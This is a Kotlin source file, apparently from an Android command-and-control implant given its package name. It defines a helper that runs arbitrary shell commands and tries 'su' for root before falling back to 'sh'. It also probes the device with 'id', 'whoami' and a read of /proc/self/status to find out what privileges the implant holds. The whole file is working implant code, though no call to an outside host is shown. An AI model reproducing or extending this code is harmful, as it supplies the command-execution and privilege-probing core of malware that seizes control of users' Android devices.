package com.c2.implant.shell

import android.os.Process
import java.io.BufferedReader
import java.io.InputStreamReader
import java.io.OutputStreamWriter

/**
 * Shell helper. The command is passed on stdin, not on argv, so embedded
 * quotes and shell metacharacters survive intact. The `method` field tells
 * the caller whether the command ran as root ("su") or as the app uid ("sh").
 */
class Uid2000Helper {

    data class ShellResult(
        val exitCode: Int,
        val output: String,
        val method: String,
        val uidBefore: Int,
        val uidAfter: Int
    )

    fun tryExecAsShell(cmd: String): ShellResult {
        val uidBefore = Process.myUid()

        tryExec(listOf("su"), cmd)?.let {
            return it.copy(uidBefore = uidBefore, uidAfter = Process.myUid())
        }
        tryExec(listOf("sh"), cmd)?.let {
            return it.copy(uidBefore = uidBefore, uidAfter = Process.myUid())
        }

        return ShellResult(
            exitCode = -1,
            output = "no su and no sh available",
            method = "none",
            uidBefore = uidBefore,
            uidAfter = Process.myUid()
        )
    }

    private fun tryExec(argv: List<String>, cmd: String): ShellResult? {
        return try {
            val pb = ProcessBuilder(argv)
            pb.redirectErrorStream(true)
            val p = pb.start()

            OutputStreamWriter(p.outputStream).use { it.write(cmd); it.write("\n") }

            val out = StringBuilder()
            BufferedReader(InputStreamReader(p.inputStream)).use { r ->
                var line = r.readLine()
                while (line != null) { out.append(line).append('\n'); line = r.readLine() }
            }
            val code = p.waitFor()
            ShellResult(
                exitCode = code,
                output = out.toString().trimEnd(),
                method = if (argv[0] == "su") "su" else "sh",
                uidBefore = Process.myUid(),
                uidAfter = Process.myUid()
            )
        } catch (_: Exception) {
            null
        }
    }

    fun probeShellContext(): Map<String, Any> = mapOf(
        "id" to tryExecAsShell("id").output.trim(),
        "whoami" to tryExecAsShell("whoami").output.trim(),
        "status" to tryExecAsShell("cat /proc/self/status | grep Uid").output.trim(),
        "myUid" to Process.myUid()
    )
}
